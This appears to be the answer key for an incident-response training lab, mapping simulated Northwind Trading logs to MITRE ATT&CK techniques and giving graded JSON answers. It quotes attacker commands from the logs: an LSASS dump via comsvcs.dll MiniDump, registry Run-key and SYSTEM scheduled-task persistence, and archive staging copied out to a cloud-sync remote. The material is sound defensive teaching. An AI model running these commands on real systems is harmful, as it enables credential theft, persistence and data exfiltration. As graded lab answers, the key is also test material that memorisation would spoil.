# Answers: Common Attack Techniques

Course: IR-200, Module 05 · Level 200 (OSIR)

Worked solutions to the Northwind Trading lab. Try each exercise first — read these only after you
have a flag or are genuinely stuck. The complete graded answer is in
[`solution_submission.json`](solution_submission.json); POST it to confirm 7/7:

```bash
curl -s http://localhost:8650/grade -H 'Content-Type: application/json' \
  --data-binary @../answers/solution_submission.json | jq .
```

Throughout, the key skill is the same: see an artifact → name the **technique** → map it to the most
specific **MITRE ATT&CK** ID the evidence supports. The grader accepts IDs case-insensitively and with
or without the sub-technique; the IDs below are the most specific ones.

---

## Exercise 1 — Opportunistic vs targeted

```bash
curl -s http://localhost:8650/incidents | jq -r '.incidents[] | "\(.id): \(.summary)"'
```

Score each against three questions: was the victim *chosen*? is there a *hands-on operator*? is the
tooling/infra *custom* to Northwind?

| Incident | Call | Deciding indicator |
|----------|------|--------------------|
| inc-1 | **opportunistic** | Commodity loader, 40k identical victims, fully automated, nothing Northwind-specific |
| inc-2 | **targeted** | Addressed by name to Finance staff, spoofs a *real* Northwind vendor, hands-on pivot |
| inc-3 | **opportunistic** | Credential-stuffing from a botnet with a leaked combo-list, sprayed at hundreds of portals |
| inc-4 | **opportunistic** | Cryptominer on an exposed Redis found by mass scanning; identical payload everywhere |
| inc-5 | **targeted** | Six-week dwell, chasing one specific M&A folder, brand-mimicking C2 infrastructure |

```json
"triage": {"inc-1":"opportunistic","inc-2":"targeted","inc-3":"opportunistic",
           "inc-4":"opportunistic","inc-5":"targeted"}
```

**Dead end:** classifying inc-5 as opportunistic because "it only used built-in tools." Living-off-
the-land says nothing about targeting — the *six-week dwell against one named dataset with custom
infra* is what makes it targeted. The technique never decides the call; customisation, victim
selection and operator presence do.

---

## Exercise 2 — Phishing / initial access

```bash
curl -s http://localhost:8650/logs/email_gateway.log
```

Three messages stand out — same subject, a `.docm` attachment, and **`spf=fail dkim=none
dmarc=fail`** — from `ap@vendor-blling.example`. The real vendor (noted in the log footer) is
`vendor-billing.example`; `vendor-blling` drops an `i`. That is a **lookalike sender** carrying a
**macro-enabled Word attachment** → **T1566.001 Spearphishing Attachment** (a URL in the body would
be `T1566.002`, delivery `link`). Delivery here is **attachment**.

Three Finance users received it (`j.okafor`, `a.mensah`, `d.rossi`). Who *executed* it?

```bash
jq -r 'select(.event=="process_create") | "\(.ts) \(.host) \(.image|split("\\")|last) <- \(.parent|split("\\")|last)"' ../lab/data/sysmon.jsonl | grep -i 'winword\|powershell'
```

```
2026-11-18T08:51:22Z ws-fin04 WINWORD.EXE <- OUTLOOK.EXE
2026-11-18T08:51:41Z ws-fin04 powershell.exe <- WINWORD.EXE
```

Only **ws-fin04** shows `WINWORD.EXE` spawning `powershell.exe` (the macro firing, T1204.002 →
T1059.001). The other two recipients never opened it. **patient_zero = ws-fin04**.

```json
"initial_access": {"technique":"T1566.001","delivery":"attachment","patient_zero":"ws-fin04"}
```

**Dead end:** marking all three recipients as patient zero. Receiving a phish is not compromise;
*executing* it is. Delivery to three mailboxes is scope, but the host that ran the payload is patient
zero.

---

## Exercise 3 — Credential theft

```bash
jq -r 'select(.event=="process_access" or (.cmdline // "" | test("comsvcs|MiniDump"))) | .' ../lab/data/sysmon.jsonl
```

```
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 712 C:\ProgramData\l.bin full
process_access -> lsass.exe  granted_access=0x1fffff  call_trace=comsvcs.dll+MiniDumpW
```

`comsvcs.dll MiniDump` is the classic living-off-the-land way to dump LSASS without dropping Mimikatz;
the Sysmon EID 10 `ProcessAccess` to `lsass.exe` from `rundll32.exe` with full access confirms it. The
EDR alert `edr-002` labels the same event. This is **T1003.001 OS Credential Dumping: LSASS Memory**
on **ws-fin04**; method token = `comsvcs_minidump` (the grader also accepts `lsass_dump`/`minidump`).

```json
"credential_access": {"technique":"T1003.001","target_host":"ws-fin04","method":"comsvcs_minidump"}
```

**Why not T1110?** `T1110` (Brute Force / Password Spraying) is credential *guessing* — many
authentication attempts from outside. The only failed logons here are a single scanner hit against
OWA (`windows_security.log`, 07:58) and one wrong-share 4625 — isolated noise, not a spray. The
credential theft here is *dumping* from a host the attacker already controls, which is `T1003`.

**Dead end:** reading the lone OWA 4625 as the credential attack. One failed login is background
internet noise, not a technique in this intrusion.

---

## Exercise 4 — Lateral movement and persistence

**Lateral movement.** Find the logon onto the second host:

```bash
grep 'EID=4624' ../lab/data/windows_security.log
```

```
host=srv-app01 EID=4624 LogonType=10 TargetUser=NORTHWIND\j.okafor SourceAddr=10.20.14.37 SourceHost=ws-fin04 ... RemoteInteractive (RDP)
```

`LogonType=10` (RemoteInteractive) sourced from ws-fin04 (10.20.14.37) is **T1021.001 Remote Services:
Remote Desktop Protocol**. The matching `mstsc.exe /v:srv-app01` on ws-fin04 in `sysmon.jsonl`
corroborates it. (`LogonType=3` is network/SMB; the svc_sql Type-3 logon is a normal Kerberos service
logon, not the attacker.)

**Persistence.** Two autostart mechanisms were planted on ws-fin04:

```bash
jq -r 'select(.cmdline // "" | test("reg add|schtasks")) | "\(.ts) \(.cmdline)"' ../lab/data/sysmon.jsonl
```

- `reg add HKCU\...\CurrentVersion\Run /v OneDriveSync ...` → **T1547.001 Registry Run Keys / Startup
  Folder**.
- `schtasks /create /tn \Microsoft\Windows\UpdateOrchestrator\SyncTask ... /sc minute /mo 10 /ru
  SYSTEM` → **T1053.005 Scheduled Task** (also Security EID 4698). Both masquerade as update tooling;
  the encoded PowerShell payload and `/ru SYSTEM` give them away.

```json
"lateral_and_persistence": {"lateral_technique":"T1021.001","persistence":["T1547.001","T1053.005"]}
```

**Dead end:** listing only one persistence mechanism. The grader wants **both** — real operators plant
redundant footholds, and missing one leaves the host re-infectable after you remove the other.

---

## Exercise 5 — C2 beaconing

```bash
grep 'cdn-telemetry.example' ../lab/data/proxy.log
```

Fifteen `POST`s to `cdn-telemetry.example/api/v1/ping`, each ~640 bytes out / ~120 in. The signal is
**regularity**, so average the gaps between timestamps:

```bash
awk '/cdn-telemetry.example \/api\/v1\/ping/{print $1}' ../lab/data/proxy.log | \
python3 -c 'import sys,datetime as d; t=[d.datetime.strptime(x.strip(),"%Y-%m-%dT%H:%M:%SZ") for x in sys]; \
print([ (t[i+1]-t[i]).seconds for i in range(len(t)-1)]); \
print("mean", sum((t[i+1]-t[i]).seconds for i in range(len(t)-1))/(len(t)-1))'
```

Gaps run 55-67 s; **mean ≈ 60 s** — a ~1-minute beacon with jitter. Carried over HTTPS to blend with
web traffic → **T1071.001 Application Layer Protocol: Web Protocols** (encryption = `T1573`). The
grader accepts an interval of 55-65.

```json
"c2": {"technique":"T1071.001","beacon_interval_seconds":60,"c2_domain":"cdn-telemetry.example"}
```

**What distinguishes it from browsing:** the real `news.example`/`weather.example`/`intranet` hits in
the same log are bursty, high-byte, and irregular. The beacon is fixed-cadence, tiny and repetitive —
that *pattern*, not the domain name, is the indicator.

**Dead end:** dismissing `cdn-telemetry.example` because "a CDN/telemetry endpoint looks normal."
Attackers pick innocuous names on purpose; the cadence betrays the beacon.

---

## Exercise 6 — Exfiltration

```bash
column -s, -t ../lab/data/netflow.csv
```

```
2026-11-18T11:09:55Z srv-app01 10.20.10.21 sync.filevault.example 203.0.113.88 443 tcp 503218944 88210 612
```

~503 MB (≈ **480 MiB**) **outbound** from srv-app01 to `sync.filevault.example:443`. The staging is in
`sysmon.jsonl`: `Compress-Archive -Path D:\Finance\Q4 -DestinationPath C:\ProgramData\q4.zip`, then
`rc.exe copy C:\ProgramData\q4.zip remote:backup` (a renamed cloud-sync client). Data going to a
**cloud storage / file-sync service** is **T1567.002 Exfiltration to Cloud Storage**.

```json
"exfil": {"technique":"T1567.002","destination":"sync.filevault.example"}
```

**Why not T1041 or T1048?** `T1041` is exfil *over the existing C2 channel* — but the data did not go
to `cdn-telemetry.example`, it went to a separate file-sync host. `T1048` is exfil over a *non-web
alternative protocol* (DNS, FTP, raw TCP) — but this is HTTPS to a cloud service. A dedicated cloud
storage destination is specifically `T1567.002`.

**Dead end:** flagging the 2.1 MB Microsoft update download or the HR workstation's news browsing.
Those are *inbound*-heavy and to benign destinations — the exfil signature is a large *outbound*
transfer to an external, unclassified host.

---

## Exercise 7 — Assemble the kill chain (capstone)

Requires Exercises 1-6 passing.

```bash
curl -s http://localhost:8650/reference | jq '.killchain_techniques_to_order'
```

Order the six by **first-observed timestamp**:

| First seen | Technique | Stage |
|-----------|-----------|-------|
| 08:42 | **T1566.001** | phishing email delivered (Initial Access) |
| 09:05 | **T1071.001** | first HTTPS beacon to cdn-telemetry.example (C2) |
| 09:20 | **T1003.001** | LSASS dump via comsvcs MiniDump (Credential Access) |
| 09:28 | **T1547.001** | Run-key persistence written (Persistence) |
| 09:35 | **T1021.001** | RDP logon onto srv-app01 (Lateral Movement) |
| 11:09 | **T1567.002** | ~480 MB upload to cloud storage (Exfiltration) |

Named Finance victims + a spoofed *real* vendor + purpose-built lookalike infrastructure =
**targeted**.

```json
"killchain": {
  "order": ["T1566.001","T1071.001","T1003.001","T1547.001","T1021.001","T1567.002"],
  "campaign_classification": "targeted"
}
```

**Model narrative:** *At 08:42 on 2026-11-18 a spearphishing attachment (T1566.001) from a lookalike
vendor domain was delivered to three Northwind Finance users; j.okafor opened the macro on WS-FIN04,
which launched PowerShell and, by 09:05, an HTTPS beacon to cdn-telemetry.example on a ~60-second
cadence (T1071.001). At 09:20 the operator dumped LSASS with comsvcs.dll MiniDump (T1003.001), then
planted a Run key and a SYSTEM scheduled task for persistence (T1547.001, T1053.005). At 09:35 they
used the stolen credentials to RDP into the Finance server SRV-APP01 (T1021.001), staged the Q4 data
with Compress-Archive, and at 11:09 exfiltrated ~480 MB to the cloud-sync host sync.filevault.example
(T1567.002). The named victims, the spoofed real vendor and the bespoke infrastructure make this a
targeted campaign, not an opportunistic one.*

**Dead end:** ordering by ATT&CK's tactic column order (Persistence before Credential Access) instead
of by observation time. The kill chain you report is the *observed* sequence for this intrusion —
here C2 established before the credential dump — so sort by timestamp.

---

## Self-check quiz

1. What three indicators separate an opportunistic attack from a targeted one, and which of them
   decided inc-5?
2. Three users received the phishing email but only one host is patient zero. What distinguishes the
   recipient list from patient zero?
3. Which three email-gateway fields, plus one sender-domain property, make the phishing case before
   you open any endpoint log?
4. Give the ATT&CK ID for the credential theft here and explain why it is `T1003`, not `T1110`.
5. Which Windows `LogonType` indicated the lateral movement, and what technique does it map to?
6. The operator planted two persistence mechanisms. Name both techniques and why removing only one is
   insufficient.
7. A beacon to `cdn-telemetry.example` and normal browsing both appear in the proxy log. What property
   of the traffic — not the domain name — identifies the beacon?
8. Why is the exfiltration `T1567.002` rather than `T1041` or `T1048`?
9. In the kill chain, C2 (T1071.001) appears *before* credential access (T1003.001). Why do you order
   the chain this way rather than by ATT&CK's tactic ordering?
10. What makes this whole campaign *targeted* rather than opportunistic?

### Answers

1. **Customisation, victim selection, and operator presence.** inc-5 is targeted because of its
   six-week dwell against one specific M&A dataset with brand-mimicking C2 infrastructure — a chosen
   victim and bespoke infra — not because of the tools it used.
2. The recipient list (three mailboxes) is *delivery scope* — who was mailed. Patient zero is the host
   that **executed** the payload (WS-FIN04, the only host where WINWORD spawned PowerShell). Receiving
   a phish is not compromise; running it is.
3. `spf=fail`, `dkim=none`, `dmarc=fail`, plus the **lookalike sender domain** (`vendor-blling.example`
   vs the real `vendor-billing.example`). Together with a `.docm` attachment that is the phishing case.
4. **T1003.001 (LSASS Memory).** It is dumping credentials from a host the attacker already controls
   (a `rundll32`/`comsvcs.dll MiniDump` process touching `lsass.exe`), not guessing credentials from
   outside with many authentication attempts, which would be `T1110`.
5. **LogonType 10** (RemoteInteractive), which maps to **T1021.001 Remote Desktop Protocol**.
6. **T1547.001 (Registry Run Key)** and **T1053.005 (Scheduled Task)**. Operators plant redundant
   footholds; remove the Run key but leave the SYSTEM scheduled task and the host re-establishes the
   implant on the next trigger.
7. Its **regularity and low volume** — ~640-byte POSTs at a fixed ~60-second cadence with small
   jitter — versus the bursty, high-byte, irregular pattern of real browsing. Beaconing is a traffic
   *pattern*, not a bad-looking name.
8. The data went to a dedicated **cloud storage / file-sync host** (`sync.filevault.example`) over
   HTTPS. `T1041` would be exfil over the *existing C2 channel* (it was a different host); `T1048`
   would be a *non-web alternative protocol* (DNS/FTP/raw TCP). Cloud-storage exfil is `T1567.002`.
9. You report the **observed** sequence of this intrusion, ordered by first-observed timestamp. Here
   the implant established C2 (09:05) before the operator ran the LSASS dump (09:20). ATT&CK's tactic
   ordering is a general taxonomy, not the timeline of a specific case.
10. It was aimed at **named Finance employees**, used a **spoofed real Northwind vendor** as the lure,
    ran on **purpose-built lookalike infrastructure**, and involved a **hands-on operator** pivoting
    and staging specific data — all the targeted indicators, none of the mass/automated opportunistic
    ones.
